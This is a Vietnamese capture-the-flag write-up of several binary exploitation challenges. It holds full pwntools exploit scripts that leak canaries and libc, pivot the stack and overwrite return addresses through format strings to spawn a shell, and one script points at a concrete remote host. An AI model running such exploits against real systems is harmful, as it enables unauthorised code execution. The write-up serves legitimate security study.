- Do lúc đầu chạy thì em bị SIGSEGV -11 nên em tìm trong binary thêm 1 lệnh ret (không ảnh hưởng tới giá trị payload) để căn lại Stack, cho rsp chia hết cho 16

<img width="946" height="413" alt="Screenshot 2026-12-26 171828" src="https://github.com/user-attachments/assets/3f45cc2c-7b87-4566-b399-a0cd011edfe6" />

- Giờ đã có được libc, giai đoạn tiếp theo em cần là Return về system để tạo shell
- Nhưng em đã dùng hết 1 lần read của place_order(), không còn hàm nào còn buffer overflow để em ghi đè saved-rip nữa

- Giờ em cần xem vị trí hiện tại em đang đứng. Em đang ở hàm main() và RBP = customer_name = 0x405060, em cần return vào chuỗi ROP của em. Nếu em thực hiện `leave` và `ret` thêm lần nữa, sau khi `mov rsp, rbp` và `pop rbp` thì ở lệnh `ret` rip sẽ nhảy vào giá trị RBP+8, tức là cusstomer_name+8.
- Vậy em chỉ cần để customer_name là 8 byte rác và customer_name+8 là chuỗi ROP mà em cần nhảy vào là em con thể tạo được shell.

<img width="1582" height="781" alt="Screenshot 2026-12-26 185103" src="https://github.com/user-attachments/assets/c9bd3aa7-d3f9-49c5-9739-537c9fdf858d" />

- Giờ em chỉ cần nhập chuỗi ROP của em vào customer_name+8 lúc nhập tên khách hàng, sau đó chọn thoát thì ở hàm main sẽ thực hiện leave và return vào chuỗi ROP của em

### RETURN TO SHELL
```py
### RET TO SHELL
pop_rdi = 0x000000000010f84b + libc.address
pop_rsi = 0x0000000000110b3d + libc.address


payload = b'A'*8        #byte rac    
payload += p64(pop_rdi) + p64(next(libc.search(b'/bin/sh\0')))      #rip
payload += p64(pop_rsi) + p64(0)     
payload += p64(libc.sym['execv'])                   
p.sendlineafter(b'lua chon> ', b'1')
p.sendlineafter(b'Ten khach hang> ', payload)
p.sendlineafter(b'lua chon> ', b'5')
```
<img width="926" height="397" alt="Screenshot 2026-12-26 191103" src="https://github.com/user-attachments/assets/9aab6499-a14f-443b-bd61-03a86fb03268" />



# Script solve của em
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-linux-x86-64.so.2",checksec=False)

context.binary = exe



if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
            b*0x0000000000401273
            c
            ''')
else:
    p = remote("addr", 1337)
ret = 0x40101a
mov_rax_rbp = 0x0000000000401180
got_puts = 0x404fc0
mov_rsi_rax = 0x4012dd
customer_name = 0x405060
### CUSTOMER NAME = GOT
p.sendlineafter(b'lua chon> ',b'1')
p.sendlineafter(b'Ten khach hang> ',p64(got_puts))

### LEAK LIBC
p.sendlineafter(b'lua chon> ',b'3')
payload = b'A'*0x40
payload += p64(customer_name)
payload += p64(mov_rax_rbp)
payload += p64(ret)
payload += p64(mov_rsi_rax)
p.sendafter(b'Ghi chu don hang> ', payload)

p.recvuntil(b'Da dat hang. Cam on quy khach.\n')
libc_leak = u64(p.recvn(6) + b'\0\0')
log.info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x87cc0

### RET TO SHELL
pop_rdi = 0x000000000010f84b + libc.address
pop_rsi = 0x0000000000110b3d + libc.address


payload = b'A'*8        #byte rac    
payload += p64(pop_rdi) + p64(next(libc.search(b'/bin/sh\0')))      #rip
payload += p64(pop_rsi) + p64(0)     
payload += p64(libc.sym['execv'])                   
p.sendlineafter(b'lua chon> ', b'1')
p.sendlineafter(b'Ten khach hang> ', payload)
p.sendlineafter(b'lua chon> ', b'5')

p.interactive()

```

# Note những điều em học được
- Bài này buộc em phải đọc sâu vào mã assembly chứ không chỉ khai thác được theo cách đọc mã C thông thường
- Em cũng cần suy nghĩ kỹ và tập trung vào điểm em đang đứng hiện tại để có thể tìm ra hướng tiếp theo 



<h1 align="center">Bổ sung chall: A gift for AT23 revenge</h1>

# IDA và Xác định bug
### Hàm main()

<img width="642" height="123" alt="Screenshot 2026-12-27 002301" src="https://github.com/user-attachments/assets/1ed5af0b-6da9-4e78-87bd-11dfe5c35df0" />

- Hàm main() gọi hàm gift()

### Hàm gift()

<img width="597" height="633" alt="Screenshot 2026-12-27 002642" src="https://github.com/user-attachments/assets/c973a593-757d-449c-916a-72d9c89fdbbe" />

- Cũng giống bài A gift for AT23, bài này cũng gặp lỗi Buffer Overflow. Nhưng lần này read chỉ còn cho nhập 42 byte thay vì 64 byte như lần trước. Lần này chỉ tràn ra có 18 byte
- Tức là nếu ghi đè cả canary và saved-rbp thì chỉ còn dư đúng 2 byte sang saved-rip.

# Lớp bảo vệ

<img width="1253" height="220" alt="Screenshot 2026-12-27 003211" src="https://github.com/user-attachments/assets/6b1ad3c5-0548-43f4-be1d-51f545c3b07f" />


# Khai thác
- Đầu tiên em cứ leak canary trước rồi quay về main.

```py
### CANARY LEAK
p.sendafter(b'> ',b'A'*25)
p.recvuntil(b'A'*25)
canary = u64(b'\x00' + p.recvn(7))
log.info("CANARY: " + hex(canary))
saved_rbp = u64(p.recvn(6) + b'\x00\x00' )
log.info("STACK LEAK SAVED RBP: " + hex(saved_rbp))

### RETURN TO MAIN
p.sendafter(b'> ',b'A'*24 + p64(canary) + p64(saved_rbp) + p8(0xa2))
```

- Sau khi leak được canary thì tiện thể leak được saved-rbp nên em lấy luôn để nếu có dùng thì dùng.
- Bước tiếp theo em cần leak được libc, nhưng số byte cần nhập tận 56 nhưng em chỉ có 42 byte 

<img width="1888" height="516" alt="Screenshot 2026-12-27 003931" src="https://github.com/user-attachments/assets/c658677b-e0d4-4e34-ac93-fd336e23167d" />


- Lúc này em suy nghĩ khá lâu vẫn chưa tìm được cách leak ra libc, nên trước mắt em quyết định leak binary trước rồi tính tiếp.


```py
### LEAK BINARY
p.sendafter(b'> ', b'A'*40)
p.recvuntil(b'A'*40)
binary_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("BINARY LEAK: " + hex(binary_leak))
exe.address = binary_leak - 0x12b0
```

- Sau khi leak được binary, ở lần read tiếp theo em cần return về hàm nào đó.
- Nếu quay về hàm main như lúc đầu thì cũng không có cách nào để mà leak ra libc cả vì số byte tràn ra không đủ
- Lúc này em chuyển sang thử khai thác với saved-rbp em leak được
- Với việc có thể ghi đè được saved-rbp, em có thể pivot stack đến 1 vùng khác, lúc đó buffer cũng bị kéo theo. Vậy nếu em kéo saved-rbp xuống 1 đoạn thì buffer cũng sẽ bị kéo xuống gần hơn với libc



<img width="483" height="62" alt="Screenshot 2026-12-27 014022" src="https://github.com/user-attachments/assets/ab256ec3-d8cc-4890-a49b-a81e2734649a" />

<img width="1447" height="802" alt="Screenshot 2026-12-27 014001" src="https://github.com/user-attachments/assets/da1eb139-1630-4731-99fb-5780044b1b81" />

- Em sẽ chọn buffer mới ngay phía trên libc 24 byte, để khi nhập đủ buffer và in ra thì sẽ in luôn libc.

### STACK PIVOT
```py
### STACK PIVOT
payload = b'B'*24 + p64(canary) + p64(saved_rbp+0xc0) + p8(0x2d)
p.sendafter(b'> ', payload)
```

<img width="947" height="602" alt="Screenshot 2026-12-27 014546" src="https://github.com/user-attachments/assets/e1f343be-4339-4be4-9228-78574a5c5476" />


- Em đã tính đúng offset cần nhảy tới, giờ còn lại phải xem có Stack Pivot thành công không

<img width="945" height="262" alt="Screenshot 2026-12-27 014758" src="https://github.com/user-attachments/assets/50faef90-957a-4985-a448-854729c279e4" />

- Ngay tại hàm read, rsi đã trỏ ngay đúng tới buffer mà em mong muốn
- Giờ chỉ cần ghi đủ 24 byte là leak được libc

### LEAK LIBC
```py
### LEAK LIBC
p.send(b'A'*24)
p.recvuntil(b'A'*24)
libc_leak = u64(p.recvn(6) + b'\x00\x00')
log,info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x2a758
log,info("LIBC BASE: " + hex(libc.address))

```

- Sau khi leak được libc thì em cần tìm cách để tạo shell, với việc ghi đè saved-rip thành chuỗi ROP là không thể vì số byte tràn không đủ.
- Nhờ việc Pivot Stack sang vùng khác để leak libc, em cũng nảy ra ý tưởng về việc Pivot Stack để nhảy vào đúng chuỗi ROP
- Cụ thể là thay vì em nhập chuỗi ROP ở saved-rip thì nếu em nhập sẵn luôn chuỗi ROP ở buffer, rồi Pivot tới vị trí mà làm sao cho saved-rip trỏ tới ngay đúng vị trí đầu buffer đang chứa chuỗi ROP.

<img width="835" height="677" alt="Screenshot 2026-12-27 023159" src="https://github.com/user-attachments/assets/8b00b96c-0020-46b2-8299-62647d36e938" />

<img width="470" height="42" alt="Screenshot 2026-12-27 023430" src="https://github.com/user-attachments/assets/9c524eaa-ab01-4f26-bf39-a7a9de17727d" />

- Em sẽ tính offset và ghi đè saved-rbp ở lần read thứ 2

<img width="930" height="325" alt="Screenshot 2026-12-27 024632" src="https://github.com/user-attachments/assets/aba74a3c-a4f2-4101-bb8b-0b5870018120" />

- Ở ngay phía dưới rbp là địa chỉ binary nữa, giờ em chỉ cần ghi đè saved-rbp thành vị trí mới, rồi ghi đè saved-rip phía dưới thành lệnh leave trong hàm gift() nữa
- Khi leave lần 1 ở cuối hàm gift(), nó sẽ nhảy vào saved-rip đã bị ghi đè thành leave -> leave lần thứ 2

<img width="1562" height="927" alt="Screenshot 2026-12-27 031421" src="https://github.com/user-attachments/assets/6388ebc0-bbb9-42e3-b0e6-25c85ca7073f" />

<img width="1652" height="937" alt="Screenshot 2026-12-27 031837" src="https://github.com/user-attachments/assets/bd50702e-ff50-4a1a-a5d7-bf0bad3e0198" />

### RETURN TO SYSTEM

```py
### RETURN TO SYSTEM
pop_rdi = 0x000000000003d61d + libc.address
payload = p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.sym['system'])
payload += p64(canary)
payload += p64(saved_rbp + 0x98)
payload += p64(exe.address + 0x12a0)
p.sendafter(b'> ', payload)

```


# Script
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a_gift_for_AT23_revenge_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.44.so",checksec=False)

context.binary = exe



if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
            b*gift+147
            c
            ''')
else:
    p = remote("addr", 1337)

### CANARY LEAK
p.sendafter(b'> ',b'A'*25)
p.recvuntil(b'A'*25)
canary = u64(b'\x00' + p.recvn(7))
log.info("CANARY: " + hex(canary))
saved_rbp = u64(p.recvn(6) + b'\x00\x00' )
log.info("STACK LEAK SAVED RBP: " + hex(saved_rbp))

### RETURN TO MAIN
p.sendafter(b'> ',b'A'*24 + p64(canary) + p64(saved_rbp) + p8(0xa2))

### LEAK BINARY
p.sendafter(b'> ', b'A'*40)
p.recvuntil(b'A'*40)
binary_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("BINARY LEAK: " + hex(binary_leak))
exe.address = binary_leak - 0x12b0


### STACK PIVOT
payload = b'B'*24 + p64(canary) + p64(saved_rbp+0xc0) + p8(0x2d)
p.sendafter(b'> ', payload)

### LEAK LIBC
p.send(b'A'*24)
p.recvuntil(b'A'*24)
libc_leak = u64(p.recvn(6) + b'\x00\x00')
log,info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x2a758
log,info("LIBC BASE: " + hex(libc.address))

### RETURN TO SYSTEM
pop_rdi = 0x000000000003d61d + libc.address
payload = p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.sym['system'])
payload += p64(canary)
payload += p64(saved_rbp + 0x98)
payload += p64(exe.address + 0x12a0)
p.sendafter(b'> ', payload)

p.interactive()
```

<h1 align="center">Bổ sung chall: KTV</h1>

# IDA
<img width="642" height="622" alt="Screenshot 2026-12-30 191702" src="https://github.com/user-attachments/assets/99b9315e-4095-4f8e-99fc-50e3f19388d2" />

- Chạy vòng lặp cho phép chọn 3 option
1. Shoutout: gọi shoutout() nhập tên vào buf và in ra chuỗi vừa nhập
2. Sing: gọi sing(), nhập lyrics vào buf và in ra chuỗi vừa nhập
3. Thoát

# Xác định Bug
<img width="1065" height="542" alt="Screenshot 2026-12-30 195547" src="https://github.com/user-attachments/assets/b82e0745-276e-4c50-b294-7574bc4d271c" />
<img width="331" height="128" alt="Screenshot 2026-12-30 195152" src="https://github.com/user-attachments/assets/9ac179c9-6427-4829-b8b2-3882ee834206" />


- Trong hàm sing() em thấy ngay lỗi Format String `printf(dest)`.

### Giải thích luồng chạy
- Đầu tiên chương trình sẽ copy "You sang: " vào biến `src`.
- Sau đó cho phép nhập vào `buf` 100 byte.
- Rồi copy `src` là "You sang: " vào `dest`. Rồi copy toàn bộ buf vừa nhập ở trên vào `v5`.
- Sau đó kiểm tra buf xem có byte `\n` hay `\r` hay không, nếu có sẽ biến nó thành byte null
- Cuối cùng là kiểm tra xem trong `buf` đã nhập có byte % và các ký tự cấm là p, s, x, X hay không. Nếu có sẽ phải nhập lại

### Cách em bypass
- Thứ nhất là lỗi Format String. Vì `printf(dest)` là in ra chuỗi "You sang: " nhưng do không có byte null để dừng in, printf sẽ tiếp tục đọc sang xuống dưới là biến `v5`. Mà `v5` là được copy từ `buf` qua nên em chỉ việc nhập Format String của em vào `buf` thôi
- Nhưng cần phải bypass kiểm tra byte cấm %. Do chương trình dùng `strchr` để kiểm tra và cũng chỉ kiểm tra `buf` chứ không kiểm tra `v5`, mà hàm đó sẽ ngắt khi gặp null byte. Nên em sẽ nhập byte `\n` vào đầu `buf`, khi chạy byte `\n` sẽ biến thành null byte đồng thời ngắt luôn kiểm tra `strchr`
- Còn has_format_conversion nó kiểm tra `dest` và sang `v5` luôn nên em phỉa dùng cách khác để leak địa chỉ libc chứ không thể leak địa chỉ bằng %p 

# Lớp bảo vệ
<img width="835" height="267" alt="Screenshot 2026-12-30 201857" src="https://github.com/user-attachments/assets/e9e35c07-22b3-41d7-a5ec-db4b0236da79" />

# Khai thác
- Vì không leak được địa chỉ từ hàm sing() nên em chuyển sang hàm khác để kiểm tra

<img width="1355" height="235" alt="Screenshot 2026-12-30 202237" src="https://github.com/user-attachments/assets/2e0faad5-48f6-417b-b643-bae9e996aede" />

- Em chạy thử đến sau khi read của hàm shoutout() thì tìm thấy luôn libc của puts ngay trên Stack. Giờ chỉ cần nhập cho chuỗi nối tới libc và in ra

### LEAK LIBC
```py
### LEAK LIBC 0x1db799
p.sendlineafter(b'choice: ', b'1')
p.sendafter(b'name: ', b'A'*0x28)

p.recvuntil(b'A'*0x28)
libc_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x8ea5a
log.info("LIBC BASE: " + hex(libc.address))
```
- Leak được libc rồi, giờ em cần tìm cách lấy được shell từ lỗi Format String.
- Không có hàm nào để tạo shell hay in flag có sẵn trong file binary. Nên giờ em chỉ còn cách ghi đè saved-rip bằng 1 chuỗi gadget và nhảy vào system()

<img width="977" height="157" alt="Screenshot 2026-12-30 203222" src="https://github.com/user-attachments/assets/fa89b59f-3dda-4b54-a77f-b169e5d7828b" />

- Ban đầu em định ghi đè mỗi one_gadget vào saved-rip hàm sing() thôi, nhưng xem thì chỉ có mỗi 1 cái duy nhất, mà em kiểm tra thì cũng không thỏa điều kiện nên không dùng cách này được
- Em sẽ quay lại cách ghi chuỗi gadget và nhảy vào system của em
- Nhưng để ghi đè được saved-rip thì em cần phải leak được Stack. Trên Stack của shoutout() có sẵn địa chỉ Stack luôn nên em dùng cách cũ để leak

### Leak Stack
```py
p.sendlineafter(b'choice: ', b'1')
p.sendafter(b'name: ', b'A'*0x20)

p.recvuntil(b'A'*0x20)
stack_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("STACK LEAK: " + hex(stack_leak))
```

- Leak được Stack rồi thì em sẽ chuẩn bị các địa chỉ và gadget cần thiết

### PREPARE
```py
pop_rdi = 0x000000000011b9ba + libc.address
binsh = next(libc.search(b'/bin/sh'))
ret = 0x00000000000289fe + libc.address            //thêm ret để Stack chia hết cho 16
system = libc.sym['system']
rip = stack_leak + 0x18                        //saved-rip
package1 = {
    (pop_rdi >> 0) & 0xffff:rip,
    (pop_rdi >> 16) & 0xffff:rip + 2,
    (pop_rdi >> 32) & 0xffff:rip + 4,
    (pop_rdi >> 48) & 0xffff:rip + 6,

}
order1 = sorted(package1)
package2 = {
    (binsh >> 0) & 0xffff:rip +8,
    (binsh >> 16) & 0xffff:rip + 10,
    (binsh >> 32) & 0xffff:rip + 12,
    (binsh >> 48) & 0xffff:rip + 14,


}
order2 = sorted(package2)

package3 = {
    (ret >> 0) & 0xffff:rip + 16,
    (ret >> 16) & 0xffff:rip + 18,
    (ret >> 32) & 0xffff:rip + 20,
    (ret >> 48) & 0xffff:rip + 22,

}
order3 = sorted(package3)

package4 = {
    (system >> 0) & 0xffff:rip + 24,
    (system >> 16) & 0xffff:rip + 26,
    (system >> 32) & 0xffff:rip + 28,
    (system >> 48) & 0xffff:rip + 30,

}
order4 = sorted(package4)
```

- Sau khi chuẩn bị xong, em sẽ tiến hành ghi đè lần lượt các địa chỉ rip+24, rip+16, rip+8, rip là system, ret, /bin/sh, pop rdi.
- Vì buffer không đủ để em ghi 1 lần hết các địa chỉ, nên em sẽ chia ra 4 lần gọi hàm sing() là 4 lần Format String
- Và vì không thể ghi hết 1 lần nên pop rdi bắt buộc phải ghi ở lần cuối để các lần trước có thể quay lại được hàm main()

### OVERWRITE
```py
payload = b'A\n'
payload += f'%{(order4[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order4[1]-order4[0]}c%17$hn'.encode()
payload += f'%{order4[2]-order4[1]}c%18$hn'.encode()
payload += f'%{order4[3]-order4[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package4[order4[0]])
payload += p64(package4[order4[1]])
payload += p64(package4[order4[2]])
payload += p64(package4[order4[3]])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### RET OVERWRITE
payload = b'A\n'
payload += f'%{(order3[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order3[1]-order3[0]}c%17$hn'.encode()
payload += f'%{order3[2]-order3[1]}c%18$hn'.encode()
payload += f'%{order3[3]-order3[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package3[order3[0]])
payload += p64(package3[order3[1]])
payload += p64(package3[order3[2]])
payload += p64(package3[order3[3]])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### /BIN/SH OVERWRITE
payload = b'A\n'
payload += f'%{(order2[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order2[1]-order2[0]}c%17$hn'.encode()
payload += f'%{order2[2]-order2[1]}c%18$hn'.encode()
payload += f'%{order2[3]-order2[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package2[order2[0]])
payload += p64(package2[order2[1]])
payload += p64(package2[order2[2]])
payload += p64(package2[order2[3]])


p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### POP RDI OVERWRITE

payload = b'A\n'
payload += f'%{(order1[0]-12)%0x10000}c%16$hn'.encode()
payload += f'%{order1[1]-order1[0]}c%17$hn'.encode()
payload += f'%{order1[2]-order1[1]}c%18$hn'.encode()
payload += f'%{order1[3]-order1[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package1[order1[0]])
payload += p64(package1[order1[1]])
payload += p64(package1[order1[2]])
payload += p64(package1[order1[3]])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

```
- Em đã tính đúng vị trí trỏ vào để ghi đè địa chỉ nhưng lúc chạy thì bị lỗi.
- Cụ thể khi em kiểm tra sau mỗi lần printf thì đến lượt /bin/sh là địa chỉ bị ghi sai

<img width="925" height="722" alt="Screenshot 2026-12-30 212834" src="https://github.com/user-attachments/assets/02426896-8f86-4e76-89c2-2e51fca75c88" />

- Sau lần printf cuối cùng thì có vẻ địa chỉ /bin/sh đã bị đổi, nên em bắt đầu đi từng lệnh từ sau lần printf thứ 3 (ghi /bin/sh)


<img width="1343" height="618" alt="Screenshot 2026-12-30 213332" src="https://github.com/user-attachments/assets/edbf0f9b-e4ec-446d-b0c7-6de458bcffe5" />

- Nguyên nhân chính làm cho địa chỉ /bin/sh thay đổi là do hmaf scanf ở main, sau khi chọn option là số 2, nó đã ghi đè số 2 chiếm 4 byte cuối vào vị trí mà em ghi /bin/sh.
- Giờ hướng giải quyết của em là phải ghi lại chuỗi /bin/sh đó trong lúc ghi pop_rdi.
- Nhưng buffer chỉ có 100 byte mà chuỗi pop_rdi của em mất 96 byte nên không đủ chỗ cho /bin/sh
- Nên em phải bỏ bớt 2 byte cuối (là byte null) của pop_rdi. Do địa chỉ saved-rip ban đầu cũng có 2 byte null ở cuối nên lúc ghi pop_rdi chỉ cần ghi 6 byte thôi, nên em sẽ bỏ 2 byte cuối của pop_rdi để thay bằng 2 byte của /bin/sh

### Sửa lại Package1
```py
package1 = {
    rip:(pop_rdi >> 0) & 0xffff,
    rip + 2:(pop_rdi >> 16) & 0xffff,
    rip + 4:(pop_rdi >> 32) & 0xffff,
    rip + 12:(binsh >> 32) & 0xffff,

}
order1 = sorted(package1, key=package1.get)
```
- Tới đây em phải sửa lại vế của package1 vì nếu để như ban đầu là `(pop_rdi >> 32) & 0xffff:rip + 4` và `(binsh >> 32) & 0xffff:rip + 12` thì dẫn đến cả 2 key bị trùng nhau, do cả 2 đều lấy 2 byte và 2 byte đó giống nhau 
- Format: Key:Value, nếu key bị trùng nhau thì key cuối cùng sẽ ghi đè lên
- Ví dụ:

<img width="1057" height="442" alt="Screenshot 2026-12-31 205605" src="https://github.com/user-attachments/assets/b2902770-eb69-47cb-bbb1-3635a76fbc2d" />

<img width="1450" height="497" alt="Screenshot 2026-12-31 210437" src="https://github.com/user-attachments/assets/5913e1ad-0fe5-4ea7-9a2f-4b7daf228334" />

- Cách ghi sau khi đổi lại thì địa chỉ rip đóng vai trò là key nên key không bị trùng, còn value có thể giống nhau

### Sửa lại pop_rdi
```py
payload = b'A\n'
payload += f'%{(package1[order1[0]]-12) % 0x10000or 0x10000}c%16$hn'.encode()
payload += f'%{(package1[order1[1]]-package1[order1[0]])%0x10000or 0x10000}c%17$hn'.encode()
payload += f'%{(package1[order1[2]]-package1[order1[1]])%0x10000or 0x10000}c%18$hn'.encode()
payload += f'%{(package1[order1[3]]-package1[order1[2]])%0x10000or 0x10000}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(order1[0])
payload += p64(order1[1])
payload += p64(order1[2])
payload += p64(order1[3])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)
```

<img width="600" height="193" alt="Screenshot 2026-12-30 215145" src="https://github.com/user-attachments/assets/db20ff76-b6e7-443a-b7d1-ab329629e5de" />

- Do package sửa lại nên em cũng sửa lại payload

# Script của em
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF('KTV_patched', checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.43.so",checksec=False)
context.binary = exe


if args.LOCAL:
    p = process([exe.path])
    if args.GDB:
        gdb.attach(p,gdbscript='''
            
            ''')
else:
    p = remote("62.171.183.36", 30015)

### LEAK LIBC 0x1db799
p.sendlineafter(b'choice: ', b'1')
p.sendafter(b'name: ', b'A'*0x28)

p.recvuntil(b'A'*0x28)
libc_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("LIBC LEAK: " + hex(libc_leak))
libc.address = libc_leak - 0x8ea5a
log.info("LIBC BASE: " + hex(libc.address))

### LEAK STACK
p.sendlineafter(b'choice: ', b'1')
p.sendafter(b'name: ', b'A'*0x20)

p.recvuntil(b'A'*0x20)
stack_leak = u64(p.recvn(6) + b'\x00\x00')
log.info("STACK LEAK: " + hex(stack_leak))

### FORMAT STRING
pop_rdi = 0x000000000011b9ba + libc.address
binsh = next(libc.search(b'/bin/sh'))
ret = 0x00000000000289fe + libc.address
system = libc.sym['system']
rip = stack_leak + 0x18
package1 = {
    rip:(pop_rdi >> 0) & 0xffff,
    rip + 2:(pop_rdi >> 16) & 0xffff,
    rip + 4:(pop_rdi >> 32) & 0xffff,
    rip + 12:(binsh >> 32) & 0xffff,

}
order1 = sorted(package1, key=package1.get)
package2 = {
    (binsh >> 0) & 0xffff:rip +8,
    (binsh >> 16) & 0xffff:rip + 10,
    (binsh >> 32) & 0xffff:rip + 12,
    (binsh >> 48) & 0xffff:rip + 14,


}
order2 = sorted(package2)

package3 = {
    (ret >> 0) & 0xffff:rip + 16,
    (ret >> 16) & 0xffff:rip + 18,
    (ret >> 32) & 0xffff:rip + 20,
    (ret >> 48) & 0xffff:rip + 22,

}
order3 = sorted(package3)

package4 = {
    (system >> 0) & 0xffff:rip + 24,
    (system >> 16) & 0xffff:rip + 26,
    (system >> 32) & 0xffff:rip + 28,
    (system >> 48) & 0xffff:rip + 30,

}
order4 = sorted(package4)


### SYSTEM OVERWRITE
payload = b'A\n'
payload += f'%{(order4[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order4[1]-order4[0]}c%17$hn'.encode()
payload += f'%{order4[2]-order4[1]}c%18$hn'.encode()
payload += f'%{order4[3]-order4[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package4[order4[0]])
payload += p64(package4[order4[1]])
payload += p64(package4[order4[2]])
payload += p64(package4[order4[3]])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### RET OVERWRITE
payload = b'A\n'
payload += f'%{(order3[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order3[1]-order3[0]}c%17$hn'.encode()
payload += f'%{order3[2]-order3[1]}c%18$hn'.encode()
payload += f'%{order3[3]-order3[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package3[order3[0]])
payload += p64(package3[order3[1]])
payload += p64(package3[order3[2]])
payload += p64(package3[order3[3]])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### /BIN/SH OVERWRITE
payload = b'A\n'
payload += f'%{(order2[0]-12)% 0x10000}c%16$hn'.encode()
payload += f'%{order2[1]-order2[0]}c%17$hn'.encode()
payload += f'%{order2[2]-order2[1]}c%18$hn'.encode()
payload += f'%{order2[3]-order2[2]}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(package2[order2[0]])
payload += p64(package2[order2[1]])
payload += p64(package2[order2[2]])
payload += p64(package2[order2[3]])


p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)

### POP RDI OVERWRITE

payload = b'A\n'
payload += f'%{(package1[order1[0]]-12) % 0x10000or 0x10000}c%16$hn'.encode()
payload += f'%{(package1[order1[1]]-package1[order1[0]])%0x10000or 0x10000}c%17$hn'.encode()
payload += f'%{(package1[order1[2]]-package1[order1[1]])%0x10000or 0x10000}c%18$hn'.encode()
payload += f'%{(package1[order1[3]]-package1[order1[2]])%0x10000or 0x10000}c%19$hn'.encode()
payload = payload.ljust(64, b'\x00')
payload += p64(order1[0])
payload += p64(order1[1])
payload += p64(order1[2])
payload += p64(order1[3])

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'lyrics: ', payload)


p.interactive() 

```

# Note 
- Bài này yêu cầu em phải hiểu kỹ luồng chạy của hàm, em cần đọc kỹ từ trên xuống và phân tích hàm làm gì, có gì để tìm cách bypass

<h1 align="center">Bổ sung chall: kcsc_recruitment</h1>

# IDA
 <img width="510" height="462" alt="Screenshot 2027-01-02 204207" src="https://github.com/user-attachments/assets/e96d7197-f427-41e8-a949-c99029930169" />

 - Hàm main() gọi hàm show_profire(), trong show_profile() sẽ gọi hàm read_feedback() và confirm() cho phép nhập dữ liệu vào

# Lớp bảo vệ
<img width="956" height="220" alt="Screenshot 2027-01-02 221433" src="https://github.com/user-attachments/assets/fdb3fb48-abe1-4b54-9829-bf8f1df89355" />



# Xác định Bug

<img width="680" height="140" alt="Screenshot 2027-01-02 220753" src="https://github.com/user-attachments/assets/f3e25c03-3959-47c0-a6ba-8dc956f59bcb" />

<img width="645" height="140" alt="Screenshot 2027-01-02 220819" src="https://github.com/user-attachments/assets/8a01def2-72da-426c-89d4-2989ac451475" />

- Cả 2 hàm read_feedback() và confirm() đều có lỗi Buffer Overflow.
- Hàm read_feedback() chỉ tràn 8 byte, tức là chỉ ghi đè qua được saved-rbp. 
- Còn hàm confirm() tràn được 40 byte, đủ cho gadget pop_rdi và return vào system. Nhưng trước tiên phải leak được libc.
- Đầu tiên phải tìm cách tận dụng lỗi BOF đầu tiên ở read_feedback()

<img width="510" height="462" alt="Screenshot 2027-01-02 204207" src="https://github.com/user-attachments/assets/7eab41b4-a71f-4e0a-a1e8-0ab29640c90b" />

- Các lệnh puts phía dưới in ra với tham số là các biến s, v2, v3 và v4. Và các biến đó đều dùng rbp làm mốc trừ đi offset để ra được vị trí của biến đó
- Vậy nếu như em ghi đè saved-rbp trong read_feedback() thì khi quay lại show_profile() và thực hiện puts thì nó sẽ in ra dữ liệu vị trí khác.
- Đồng nghĩa với việc em phải brute-force saved-rbp

# Khai thác

- Em sẽ ghi đè thử byte 0x68 vào đầu saved-rbp và chạy thử xem có leak ra được libc không

<img width="1917" height="280" alt="Screenshot 2027-01-02 172406" src="https://github.com/user-attachments/assets/5ed57fbb-8470-45ec-9dd6-5015e79738ac" />


- Khá may mắn khi chỉ mới chạy khoảng 5-6 lần thì em đã leak được ngay libc. Leak xong thì em chỉ cần tính offset tới libc base rồi tìm gadget nữa là được.
- Nhưng lúc chạy thật thì brute-force có khi rất nhiều lần mới dính được nên em sẽ cho 1 vòng lặp chạy lại chương trình liên tục cho tới khi nào bắt được đúng libc base thì dừng

